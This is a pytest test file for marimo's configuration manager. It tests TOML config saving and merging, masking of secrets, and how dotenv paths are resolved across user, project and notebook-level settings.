from __future__ import annotations

import textwrap
from typing import TYPE_CHECKING, Any, cast
from unittest.mock import patch

import pytest
from msgspec import ValidationError

from marimo._config.config import PartialMarimoConfig, merge_default_config
from marimo._config.config_schema import MarimoConfig
from marimo._config.manager import (
    EnvVarReader,
    MarimoConfigManager,
    OverrideConfigReader,
    ProjectConfigReader,
    ScriptConfigReader,
    SecurityConfigReader,
    UserConfigStore,
    get_default_config_manager,
)
from marimo._config.settings import GLOBAL_SETTINGS

if TYPE_CHECKING:
    from pathlib import Path


@pytest.fixture
def user_config_store(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> UserConfigStore:
    store = UserConfigStore()
    path = tmp_path / "marimo.toml"
    monkeypatch.setattr(store, "get_config_path", lambda: str(path))
    return store


@patch("tomlkit.dumps", return_value="")
def test_save_config(
    mock_dump: Any, user_config_store: UserConfigStore
) -> None:
    mock_config = (merge_default_config(PartialMarimoConfig())).to_dict()
    user_config_store._load_config = lambda _path: mock_config

    result = (user_config_store.save_config(mock_config)).to_dict()

    assert result == mock_config

    assert (
        MarimoConfig.from_dict(mock_dump.mock_calls[0][1][0]).to_dict()
        == mock_config
    )


@pytest.mark.parametrize(
    "invalid_toml",
    ['[keymap]\npreset = "default"\n', "[display\n"],
)
def test_save_config_preserves_unparseable_file(
    tmp_path: Path, invalid_toml: str
) -> None:
    config_path = tmp_path / "marimo.toml"
    original = (
        '[keymap]\npreset = "vim"\n'
        '[ai]\nrules = "prefer polars"\n' + invalid_toml
    ).encode()
    config_path.write_bytes(original)
    store = UserConfigStore()

    with patch.object(store, "get_config_path", return_value=str(config_path)):
        # Reads remain tolerant, but saving must not turn the fallback into a write.
        assert store.read() == {}
        with pytest.raises(
            ValueError, match="Fix the file before saving"
        ) as exc:
            store.save_config({"display": {"theme": "dark"}})

    assert str(config_path) in str(exc.value)
    assert exc.value.__cause__ is not None
    assert str(exc.value.__cause__) in str(exc.value)
    assert config_path.read_bytes() == original


def test_save_config_preserves_existing_settings(tmp_path: Path) -> None:
    from marimo._utils.toml import toml_reader

    config_path = tmp_path / "marimo.toml"
    config_path.write_text(
        '[keymap]\npreset = "vim"\n[ai]\nrules = "prefer polars"\n'
    )
    store = UserConfigStore()
    with patch.object(store, "get_config_path", return_value=str(config_path)):
        store.save_config({"display": {"theme": "dark"}})

    config = toml_reader.read(config_path)
    assert (
        config["keymap"]["preset"],
        config["ai"]["rules"],
        config["display"]["theme"],
    ) == ("vim", "prefer polars", "dark")


def test_save_config_merges_the_validated_snapshot(tmp_path: Path) -> None:
    from marimo._config.reader import read_marimo_config
    from marimo._utils.toml import toml_reader

    config_path = tmp_path / "marimo.toml"
    config_path.write_text('[ai]\nrules = "prefer polars"\n')
    original = read_marimo_config(str(config_path))
    store = UserConfigStore()
    with (
        patch.object(store, "get_config_path", return_value=str(config_path)),
        patch(
            "marimo._config.manager.read_marimo_config",
            side_effect=[
                original,
                ValueError("file changed before rereading"),
            ],
        ) as read_config,
    ):
        store.save_config({"display": {"theme": "dark"}})

    read_config.assert_called_once_with(str(config_path))
    config = toml_reader.read(config_path)
    assert (config["ai"]["rules"], config["display"]["theme"]) == (
        "prefer polars",
        "dark",
    )


def test_save_config_creates_missing_file(tmp_path: Path) -> None:
    config_path = tmp_path / "marimo.toml"
    store = UserConfigStore()
    with patch.object(store, "get_config_path", return_value=str(config_path)):
        assert store.read() == {}
        saved = store.save_config({"display": {"theme": "dark"}})

    assert config_path.is_file()
    assert saved.display.theme == "dark"


@pytest.mark.parametrize("existing", [True, False])
def test_serialization_failure_does_not_touch_config(
    tmp_path: Path, existing: bool
) -> None:
    config_path = tmp_path / "marimo.toml"
    original = '[display]\ntheme = "dark"\n'
    if existing:
        config_path.write_text(original)
    store = UserConfigStore()
    with patch.object(store, "get_config_path", return_value=str(config_path)):
        with pytest.raises(TypeError, match="NoneType"):
            store.save_config({"future_setting": [None]})

    if existing:
        assert config_path.read_text() == original
    else:
        assert not config_path.exists()


def test_save_config_round_trips_unnamed_folder(tmp_path: Path) -> None:
    import tomlkit

    config_path = tmp_path / "marimo.toml"
    original = {"file_browser": {"folders": [{"path": "/data"}]}}
    config_path.write_text(tomlkit.dumps(original))
    store = UserConfigStore()
    with patch.object(store, "get_config_path", return_value=str(config_path)):
        manager = MarimoConfigManager(store)
        before = manager.get_config()
        saved = store.save_config(before)
        assert (
            manager.get_config().to_dict()
            == saved.to_dict()
            == before.to_dict()
        )
        assert store.read()["file_browser"] == original["file_browser"]


@pytest.mark.parametrize(
    "edit",
    [
        {"diagnostics": {"sql_linter": False}},
        {"completion": {"signature_hint_on_typing": True}},
    ],
)
def test_save_config_preserves_unrelated_invalid_values(
    tmp_path: Path, edit: PartialMarimoConfig
) -> None:
    config_path = tmp_path / "marimo.toml"
    config_path.write_text('[completion]\ncopilot = "invalid"\n')
    store = UserConfigStore()
    with patch.object(store, "get_config_path", return_value=str(config_path)):
        saved = store.save_config(edit)
        written = store.read()
        assert written["completion"]["copilot"] == "invalid"
        assert saved.completion.copilot is False
        for section, fields in edit.items():
            assert written[section].items() >= fields.items()

        original = config_path.read_bytes()
        with pytest.raises(ValidationError):
            store.save_config({"completion": {"copilot": "still invalid"}})
        assert config_path.read_bytes() == original

        saved = store.save_config({"completion": {"copilot": "github"}})
        assert store.read()["completion"]["copilot"] == "github"
        assert saved.completion.copilot == "github"


@pytest.mark.parametrize("existing", [True, False])
def test_invalid_config_is_not_saved(tmp_path: Path, existing: bool) -> None:
    config_path = tmp_path / "marimo.toml"
    original = '[display]\ntheme = "dark"\n'
    if existing:
        config_path.write_text(original)
    store = UserConfigStore()
    with patch.object(store, "get_config_path", return_value=str(config_path)):
        with pytest.raises(ValidationError):
            store.save_config(
                {"completion": {"activate_on_typing": "invalid"}}
            )

    if existing:
        assert config_path.read_text() == original
    else:
        assert not config_path.exists()


def test_save_config_preserves_unreadable_file(tmp_path: Path) -> None:
    config_path = tmp_path / "marimo.toml"
    original = '[ai]\nrules = "prefer polars"\n'
    config_path.write_text(original)
    store = UserConfigStore()
    with (
        patch.object(store, "get_config_path", return_value=str(config_path)),
        patch(
            "marimo._config.manager.read_marimo_config",
            side_effect=PermissionError("Permission denied"),
        ),
    ):
        assert store.read() == {}
        with pytest.raises(ValueError, match="Permission denied"):
            store.save_config({"display": {"theme": "dark"}})

    assert config_path.read_text() == original


def test_save_config_is_deterministic(tmp_path: Path) -> None:
    """Two configs with identical content but different dict insertion
    order must serialize to the same bytes.

    Probabilistic guard: order depends on PYTHONHASHSEED, so this test catches
    the regression on roughly 9 in 10 random pytest invocations rather than
    every run. The fixture is intentionally wide (many out-of-order keys across
    several tables) to maximize the per-seed catch rate.
    """

    config_path = tmp_path / "marimo.toml"
    manager = UserConfigStore()
    manager.get_config_path = lambda: str(config_path)  # type: ignore[method-assign]

    a = PartialMarimoConfig(
        runtime={  # type: ignore[typeddict-item]
            "auto_reload": "off",
            "auto_instantiate": True,
            "on_cell_change": "autorun",
            "watcher_on_save": "lazy",
            "reactive_tests": False,
        },
        ai={
            "open_ai": {"api_key": "k", "model": "m", "base_url": "u"},
            "models": {  # type: ignore[typeddict-item]
                "chat_model": "c",
                "edit_model": "e",
                "autocomplete_model": "a",
            },
        },
        display={  # type: ignore[typeddict-item]
            "theme": "light",
            "code_editor_font_size": 14,
            "cell_output": "below",
            "dataframes": "rich",
            "default_table_page_size": 10,
        },
        save={  # type: ignore[typeddict-item]
            "autosave": "off",
            "autosave_delay": 1000,
            "format_on_save": False,
        },
        completion={  # type: ignore[typeddict-item]
            "activate_on_typing": True,
            "signature_hint_on_typing": True,
            "copilot": False,
        },
        keymap={"preset": "default", "destructive_delete": False},  # type: ignore[typeddict-item]
        server={  # type: ignore[typeddict-item]
            "browser": "default",
            "follow_symlink": False,
        },
        package_management={"manager": "uv"},
        formatting={"line_length": 79},
    )
    # b is `a` with every dict's keys reversed.
    b = PartialMarimoConfig(
        formatting={"line_length": 79},
        package_management={"manager": "uv"},
        server={  # type: ignore[typeddict-item]
            "follow_symlink": False,
            "browser": "default",
        },
        keymap={"destructive_delete": False, "preset": "default"},  # type: ignore[typeddict-item]
        completion={  # type: ignore[typeddict-item]
            "copilot": False,
            "signature_hint_on_typing": True,
            "activate_on_typing": True,
        },
        save={  # type: ignore[typeddict-item]
            "format_on_save": False,
            "autosave_delay": 1000,
            "autosave": "off",
        },
        display={  # type: ignore[typeddict-item]
            "default_table_page_size": 10,
            "dataframes": "rich",
            "cell_output": "below",
            "code_editor_font_size": 14,
            "theme": "light",
        },
        ai={
            "models": {  # type: ignore[typeddict-item]
                "autocomplete_model": "a",
                "edit_model": "e",
                "chat_model": "c",
            },
            "open_ai": {"base_url": "u", "model": "m", "api_key": "k"},
        },
        runtime={  # type: ignore[typeddict-item]
            "reactive_tests": False,
            "watcher_on_save": "lazy",
            "on_cell_change": "autorun",
            "auto_instantiate": True,
            "auto_reload": "off",
        },
    )

    manager._load_config = lambda _path: dict(a)
    manager.save_config(a)
    bytes_a = config_path.read_bytes()

    manager._load_config = lambda _path: dict(b)
    manager.save_config(b)
    bytes_b = config_path.read_bytes()

    assert bytes_a == bytes_b


@patch("tomlkit.dumps", return_value="")
def test_save_config_none_deletes_key(
    mock_dump: Any, user_config_store: UserConfigStore
) -> None:
    """None-as-delete: sending {ai: {max_tokens: None}} removes the key."""
    mock_config = (
        merge_default_config(
            PartialMarimoConfig(ai={"max_tokens": 8192, "rules": "be terse"})
        )
    ).to_dict()
    user_config_store._load_config = lambda _path: mock_config

    (
        user_config_store.save_config(
            cast(
                PartialMarimoConfig,
                {"ai": {"max_tokens": None}},
            )
        )
    ).to_dict()

    written = mock_dump.mock_calls[0][1][0]
    assert "max_tokens" not in written["ai"]
    # sibling key untouched
    assert written["ai"]["rules"] == "be terse"


def test_save_config_with_none_does_not_raise(tmp_path: Path) -> None:
    """Regression guard: TOML has no null type, so a None value reaching
    tomlkit.dump raises ConvertError. drop_none_values must strip it first,
    making the real (unmocked) save succeed and omit the key."""
    config_path = tmp_path / "marimo.toml"
    mock_config = (
        merge_default_config(
            PartialMarimoConfig(ai={"max_tokens": 8192, "rules": "be terse"})
        )
    ).to_dict()
    manager = UserConfigStore()
    manager._load_config = lambda _path: mock_config

    with patch.object(
        manager, "get_config_path", return_value=str(config_path)
    ):
        (
            manager.save_config(
                cast(PartialMarimoConfig, {"ai": {"max_tokens": None}})
            )
        ).to_dict()

    contents = config_path.read_text()
    assert "max_tokens" not in contents
    assert "be terse" in contents


def test_user_config_keeps_empty_dotenv(tmp_path: Path) -> None:
    """An explicit empty list disables loading in user configuration too."""
    config_path = tmp_path / "marimo.toml"
    config_path.write_text("[runtime]\ndotenv = []\n")
    manager = UserConfigStore()
    manager.get_config_path = lambda: str(config_path)  # type: ignore[method-assign]

    config = (
        MarimoConfigManager(manager).get_user_config(hide_secrets=False)
    ).to_dict()
    assert config["runtime"]["dotenv"] == []


@pytest.mark.parametrize(
    ("contents", "expected"),
    [
        ("", None),
        ("[runtime]\ndotenv = []\n", []),
        ('[runtime]\ndotenv = ["secret.env"]\n', ["secret.env"]),
    ],
)
def test_saving_masked_config_preserves_dotenv_choice(
    tmp_path: Path,
    contents: str,
    expected: list[str] | None,
) -> None:
    path = tmp_path / "marimo.toml"
    path.write_text(contents)
    store = UserConfigStore()
    store.get_config_path = lambda: str(path)  # type: ignore[method-assign]
    manager = MarimoConfigManager(store)
    masked = (manager.get_user_config()).to_dict()
    masked["display"]["theme"] = "dark"
    (manager.save_config(masked)).to_dict()
    assert (manager.get_user_config(hide_secrets=False)).to_dict()[
        "runtime"
    ].get("dotenv") == expected
    assert (manager.get_user_config()).to_dict()["display"]["theme"] == "dark"


def test_user_config_keeps_populated_dotenv(tmp_path: Path) -> None:
    config_path = tmp_path / "marimo.toml"
    dotenv = tmp_path / ".env.user"
    config_path.write_text(f'[runtime]\ndotenv = ["{dotenv.as_posix()}"]\n')
    manager = UserConfigStore()
    manager.get_config_path = lambda: str(config_path)  # type: ignore[method-assign]

    config = (
        MarimoConfigManager(manager).get_user_config(hide_secrets=False)
    ).to_dict()
    assert config["runtime"]["dotenv"] == [dotenv.as_posix()]


def test_drop_none_values_strips_nested_none() -> None:
    from marimo._config.utils import drop_none_values

    d: dict[str, Any] = {
        "keep": 1,
        "drop": None,
        "nested": {"keep": "x", "drop": None},
        "tables": [{"keep": "x", "drop": None}],
    }
    drop_none_values(d)
    assert d == {
        "keep": 1,
        "nested": {"keep": "x"},
        "tables": [{"keep": "x"}],
    }


@patch("tomlkit.dumps", return_value="")
def test_can_save_secrets(
    mock_dump: Any, user_config_store: UserConfigStore
) -> None:
    mock_config = (merge_default_config(PartialMarimoConfig())).to_dict()
    user_config_store._load_config = lambda _path: mock_config

    new_config = user_config_store.save_config(
        (
            merge_default_config(
                PartialMarimoConfig(
                    ai={"open_ai": {"api_key": "super_secret"}}
                )
            )
        ).to_dict()
    )
    user_config_store._load_config = lambda _path: new_config.to_dict()

    assert (
        mock_dump.mock_calls[0][1][0]["ai"]["open_ai"]["api_key"]
        == "super_secret"
    )

    # Do not overwrite secrets
    (
        user_config_store.save_config(
            (
                merge_default_config(
                    PartialMarimoConfig(
                        ai={"open_ai": {"api_key": "********"}}
                    )
                )
            ).to_dict()
        )
    ).to_dict()
    assert (
        mock_dump.mock_calls[1][1][0]["ai"]["open_ai"]["api_key"]
        == "super_secret"
    )


def test_can_read_secrets() -> None:
    manager = UserConfigStore()
    mock_config = merge_default_config(
        PartialMarimoConfig(ai={"open_ai": {"api_key": "super_secret"}})
    ).to_dict()
    manager._load_config = lambda _path: mock_config

    assert (MarimoConfigManager(manager).get_user_config()).to_dict()["ai"][
        "open_ai"
    ]["api_key"] == "********"
    assert (
        MarimoConfigManager(manager).get_user_config(hide_secrets=False)
    ).to_dict()["ai"]["open_ai"]["api_key"] == "super_secret"


def test_get_config() -> None:
    mock_config = (merge_default_config(PartialMarimoConfig())).to_dict()
    manager = UserConfigStore()
    manager._load_config = lambda _path: mock_config

    result = (MarimoConfigManager(manager).get_user_config()).to_dict()

    assert result == mock_config


@pytest.mark.parametrize(
    ("copilot", "expected", "invalid"),
    [
        ("codeium", False, False),
        (False, False, False),
        (True, True, False),
        ("github", "github", False),
        ("custom", "custom", False),
        ("invalid", False, True),
    ],
)
@pytest.mark.parametrize("source", ["user", "override"])
def test_get_config_normalizes_legacy_copilot(
    tmp_path: Path,
    copilot: bool | str,
    expected: bool | str,
    invalid: bool,
    source: str,
) -> None:
    config_path = tmp_path / "marimo.toml"
    config_path.write_text("")
    values = {"completion": {"copilot": copilot}}
    user = UserConfigStore()
    with (
        patch.object(user, "get_config_path", return_value=str(config_path)),
        patch.object(
            user,
            "_load_config",
            return_value=values if source == "user" else {},
        ),
        patch("marimo._config.manager.LOGGER.error") as log_error,
    ):
        manager = MarimoConfigManager(
            user,
            OverrideConfigReader(values if source == "override" else {}),
        )
        for _ in range(3):
            assert manager.get_config().completion.copilot == expected
        assert log_error.call_count == (1 if invalid else 0)
    assert values == {"completion": {"copilot": copilot}}


def test_get_config_with_override() -> None:
    mock_config = (merge_default_config(PartialMarimoConfig())).to_dict()
    user = UserConfigStore()
    user._load_config = lambda _path: mock_config

    manager = MarimoConfigManager(
        user,
        OverrideConfigReader(
            {
                "runtime": {
                    "on_cell_change": "autorun",
                    "auto_instantiate": True,
                    "auto_reload": "lazy",
                    "watcher_on_save": "lazy",
                }
            }
        ),
    )
    assert (manager.get_config()).to_dict()["runtime"]["auto_reload"] == "lazy"

    manager = get_default_config_manager(current_path=None).with_overrides(
        {
            "runtime": {
                "on_cell_change": "autorun",
                "auto_instantiate": True,
                "auto_reload": "lazy",
                "watcher_on_save": "lazy",
            }
        }
    )
    assert (manager.get_config()).to_dict()["runtime"]["auto_reload"] == "lazy"


def test_with_multiple_overrides() -> None:
    manager = get_default_config_manager(current_path=None).with_overrides(
        {
            "package_management": {
                "manager": "pixi",
            }
        }
    )
    assert (manager.get_config()).to_dict()["package_management"][
        "manager"
    ] == "pixi"

    next_manager = manager.with_overrides(
        {
            "package_management": {
                "manager": "uv",
            }
        }
    )
    assert (next_manager.get_config()).to_dict()["package_management"][
        "manager"
    ] == "uv"

    assert (manager.get_config()).to_dict()["package_management"][
        "manager"
    ] == "pixi"


def test_project_config_default_dotenv(tmp_path: Path) -> None:
    # Even if the pyproject.toml does not have a marimo section,
    # at runtime the dotenv default should be injected.
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = ""
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    notebook_path = tmp_path / "notebook.py"
    notebook_content = "import marimo as mo"
    notebook_path.write_text(textwrap.dedent(notebook_content))
    (tmp_path / ".env").touch()
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(tmp_path / ".env")]


def test_project_config_dotenv_without_pyproject(tmp_path: Path) -> None:
    # Standalone notebooks (e.g. PEP 723 sandboxes) have no pyproject.toml to
    # anchor on, so the dotenv default resolves next to the notebook.
    notebook_path = tmp_path / "notebook.py"
    notebook_path.write_text("import marimo as mo")

    (tmp_path / ".env").touch()
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(tmp_path / ".env")]


def test_project_config_dotenv_without_pyproject_directory(
    tmp_path: Path,
) -> None:
    (tmp_path / ".env").touch()
    manager = get_default_config_manager(current_path=str(tmp_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(tmp_path / ".env")]


def test_default_dotenv_is_masked_with_the_other_secrets(
    tmp_path: Path,
) -> None:
    # The computed default is a runtime.dotenv entry like any other, so a
    # masked read must hide it too.
    notebook_path = tmp_path / "notebook.py"
    notebook_path.write_text("import marimo as mo")

    (tmp_path / ".env").touch()
    manager = get_default_config_manager(current_path=str(notebook_path))
    assert "dotenv" not in (manager.get_config()).to_dict()["runtime"]
    assert (manager.get_config(hide_secrets=False)).to_dict()["runtime"][
        "dotenv"
    ] == [str(tmp_path / ".env")]


def test_project_config_empty_dotenv_opts_out(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    notebook_path = _write_dotenv_project(tmp_path, "")
    (notebook_path.parent / ".env").write_text("KEY=value")

    monkeypatch.chdir(notebook_path.parent)
    manager = get_default_config_manager(current_path=str(notebook_path))
    assert (manager.get_config(hide_secrets=False)).to_dict()["runtime"][
        "dotenv"
    ] == []


def test_default_dotenv_skips_the_home_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # `marimo edit ~/nb.py`, or `marimo edit` run from ~, would otherwise load
    # ~/.env and list its keys in the secrets panel.
    _isolate_user_config(monkeypatch, tmp_path, "")
    home = tmp_path / "home"
    home.mkdir()
    (home / ".env").write_text("KEY=value")
    _set_home(monkeypatch, home)
    notebook_path = home / "nb.py"
    notebook_path.write_text("import marimo as mo")

    for start_path in (notebook_path, home):
        manager = get_default_config_manager(current_path=str(start_path))
        config = (manager.get_config(hide_secrets=False)).to_dict()
        assert "dotenv" not in config["runtime"]


def test_default_dotenv_applies_to_a_pyproject_in_the_home_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # A pyproject.toml in ~ is a deliberate project root, so the pre-existing
    # default stays.
    _isolate_user_config(monkeypatch, tmp_path, "")
    home = tmp_path / "home"
    home.mkdir()
    (home / "pyproject.toml").write_text("")
    _set_home(monkeypatch, home)
    notebook_path = home / "nb.py"
    notebook_path.write_text("import marimo as mo")

    (home / ".env").touch()
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(home / ".env")]


def test_explicit_dotenv_resolves_in_the_home_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _isolate_user_config(monkeypatch, tmp_path, "")
    home = tmp_path / "home"
    home.mkdir()
    _set_home(monkeypatch, home)
    notebook_path = home / "nb.py"
    notebook_path.write_text(
        textwrap.dedent(
            """
            # /// script
            # [tool.marimo.runtime]
            # dotenv = [".env"]
            # ///
            import marimo as mo
            """
        )
    )

    config = ScriptConfigReader(str(notebook_path)).read()
    assert config["runtime"]["dotenv"] == [str(home / ".env")]


def test_directory_workspace_dotenv_anchors_on_the_notebook(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # `marimo edit repo/` reads project config from repo/, but each session
    # layers the notebook's script config on top. The notebook-level default
    # follows the same precedence, so repo/sub/app.py gets repo/sub/.env.
    _isolate_user_config(monkeypatch, tmp_path, "")
    repo = tmp_path / "repo"
    sub = repo / "sub"
    sub.mkdir(parents=True)
    (repo / ".env").write_text("KEY=repo")
    (sub / ".env").write_text("KEY=sub")
    notebook_path = sub / "app.py"
    notebook_path.write_text("import marimo as mo")

    workspace = get_default_config_manager(current_path=str(repo))
    session = workspace.with_partial(ScriptConfigReader(str(notebook_path)))
    config = (session.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(sub / ".env")]
    assert "runtime" not in session.get_config_overrides(hide_secrets=False)


def test_directory_workspace_dotenv_keeps_the_pyproject_root(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _isolate_user_config(monkeypatch, tmp_path, "")
    repo = tmp_path / "repo"
    sub = repo / "sub"
    sub.mkdir(parents=True)
    (repo / "pyproject.toml").write_text("")
    notebook_path = sub / "app.py"
    notebook_path.write_text("import marimo as mo")

    (repo / ".env").touch()
    workspace = get_default_config_manager(current_path=str(repo))
    session = workspace.with_partial(ScriptConfigReader(str(notebook_path)))
    config = (session.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(repo / ".env")]


def test_directory_workspace_dotenv_falls_back_to_the_workspace_root(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # A new, unsaved notebook has no path to anchor on.
    _isolate_user_config(monkeypatch, tmp_path, "")
    repo = tmp_path / "repo"
    repo.mkdir()

    (repo / ".env").touch()
    workspace = get_default_config_manager(current_path=str(repo))
    session = workspace.with_partial(ScriptConfigReader(None))
    config = (session.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(repo / ".env")]


def test_project_config_dotenv_prefers_pyproject_root(tmp_path: Path) -> None:
    # When a pyproject.toml exists, it stays the anchor even if the notebook
    # lives in a subdirectory.
    (tmp_path / "pyproject.toml").write_text("")
    notebooks = tmp_path / "notebooks"
    notebooks.mkdir()
    notebook_path = notebooks / "notebook.py"
    notebook_path.write_text("import marimo as mo")

    (tmp_path / ".env").touch()
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(tmp_path / ".env")]


def _write_dotenv_project(tmp_path: Path, dotenv_entries: str) -> Path:
    """Write a project with runtime.dotenv set, return its notebook path."""
    project = tmp_path / "project"
    project.mkdir(exist_ok=True)
    (project / "pyproject.toml").write_text(
        textwrap.dedent(
            f"""
            [tool.marimo.runtime]
            dotenv = [{dotenv_entries}]
            """
        )
    )
    notebook_path = project / "notebook.py"
    notebook_path.write_text("import marimo as mo")
    return notebook_path


def test_project_config_dotenv_allows_subdirectory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    notebook_path = _write_dotenv_project(tmp_path, '"config/.env"')
    config_dir = notebook_path.parent / "config"
    config_dir.mkdir()
    (config_dir / ".env").write_text("KEY=value")

    monkeypatch.chdir(notebook_path.parent)
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(config_dir / ".env")]


def _isolate_user_config(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, contents: str
) -> None:
    """Point the user configuration at a temporary marimo.toml."""
    config_path = tmp_path / "user" / "marimo.toml"
    config_path.parent.mkdir(parents=True, exist_ok=True)
    config_path.write_text(textwrap.dedent(contents))
    monkeypatch.setattr(
        "marimo._config.manager.get_user_config_path",
        lambda: str(config_path),
    )


def _set_home(monkeypatch: pytest.MonkeyPatch, home: Path) -> None:
    """Point `~` at a temporary directory on every platform."""
    # NB. os.path.expanduser reads HOME on POSIX and USERPROFILE on Windows.
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("USERPROFILE", str(home))


def _write_notebook(tmp_path: Path, *, with_pyproject: bool) -> Path:
    """Write a notebook, under a pyproject.toml that says nothing about dotenv."""
    project = tmp_path / "project"
    project.mkdir()
    if with_pyproject:
        (project / "pyproject.toml").write_text(
            textwrap.dedent(
                """
                [tool.marimo.formatting]
                line_length = 100
                """
            )
        )
    notebook_path = project / "notebook.py"
    notebook_path.write_text("import marimo as mo")
    return notebook_path


@pytest.mark.parametrize("with_pyproject", [True, False])
def test_user_config_dotenv_beats_the_default(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, with_pyproject: bool
) -> None:
    # The default is resolved from the notebook location, so it must not
    # outrank a dotenv the user wrote in their own configuration.
    outside = tmp_path / "outside" / ".env"
    outside.parent.mkdir()
    outside.write_text("KEY=value")
    _isolate_user_config(
        monkeypatch,
        tmp_path,
        f"""
        [runtime]
        dotenv = ["{outside.as_posix()}"]
        """,
    )
    notebook_path = _write_notebook(tmp_path, with_pyproject=with_pyproject)

    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [outside.as_posix()]


@pytest.mark.parametrize("with_pyproject", [True, False])
def test_default_dotenv_applies_with_an_empty_user_config(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, with_pyproject: bool
) -> None:
    _isolate_user_config(monkeypatch, tmp_path, "")
    notebook_path = _write_notebook(tmp_path, with_pyproject=with_pyproject)

    (notebook_path.parent / ".env").touch()
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(notebook_path.parent / ".env")]


def test_user_config_empty_dotenv_disables_default(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _isolate_user_config(
        monkeypatch,
        tmp_path,
        """
        [runtime]
        dotenv = []
        """,
    )
    notebook_path = _write_notebook(tmp_path, with_pyproject=False)

    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == []


def test_project_dotenv_beats_user_config(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    user_env = tmp_path / "user" / ".env"
    user_env.parent.mkdir(exist_ok=True)
    user_env.write_text("KEY=value")
    _isolate_user_config(
        monkeypatch,
        tmp_path,
        f"""
        [runtime]
        dotenv = ["{user_env.as_posix()}"]
        """,
    )
    notebook_path = _write_dotenv_project(tmp_path, '".env"')

    monkeypatch.chdir(notebook_path.parent)
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [str(notebook_path.parent / ".env")]


def test_project_config_dotenv_keeps_absolute_and_parent_paths(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # Configs such as dotenv = ["../shared/.env"] predate this anchoring, so
    # entries leaving the project directory still resolve.
    shared = tmp_path / "shared" / ".env"
    notebook_path = _write_dotenv_project(
        tmp_path, f'".env", "../shared/.env", "{shared.as_posix()}"'
    )

    monkeypatch.chdir(notebook_path.parent)
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()
    assert config["runtime"]["dotenv"] == [
        str(notebook_path.parent / ".env"),
        str(notebook_path.parent / "../shared/.env"),
        str(shared),
    ]


@pytest.mark.parametrize("with_pyproject", [True, False])
def test_default_dotenv_is_not_a_config_override(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, with_pyproject: bool
) -> None:
    # The editor greys out settings reported here, so a default nobody wrote
    # must not appear.
    _isolate_user_config(monkeypatch, tmp_path, "")
    notebook_path = _write_notebook(tmp_path, with_pyproject=with_pyproject)

    manager = get_default_config_manager(current_path=str(notebook_path))
    overrides = manager.get_config_overrides(hide_secrets=False)
    assert "runtime" not in overrides


def test_project_config_manager_with_script_metadata(tmp_path: Path) -> None:
    # Create a notebook file with script metadata
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # requires-python = ">=3.11"
    # dependencies = ["polars"]
    # [tool.marimo]
    # formatting = {line_length = 79}
    # [tool.marimo.save]
    # autosave_delay = 1000
    # ///

    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    # Create a pyproject.toml file
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = """
    [tool.marimo]
    formatting = {line_length = 100}
    [tool.marimo.save]
    format_on_save = true
    autosave = "after_delay"
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    # Initialize ProjectConfigReader with the notebook path
    manager = get_default_config_manager(current_path=str(notebook_path))
    config = manager.get_config_overrides(hide_secrets=False)

    # Verify that script metadata takes precedence over pyproject.toml.
    # runtime.dotenv is absent: neither file sets it, and the default the
    # project computes is not an override, so the editor does not grey the
    # setting out.
    assert config == {
        "formatting": {"line_length": 79},  # From script metadata
        "save": {
            "autosave_delay": 1000,  # From script metadata
            "format_on_save": True,  # From pyproject.toml
            "autosave": "after_delay",  # From pyproject.toml
        },
    }


def test_script_config_manager_empty_file(tmp_path: Path) -> None:
    notebook_path = tmp_path / "notebook.py"
    notebook_path.write_text("import marimo as mo")

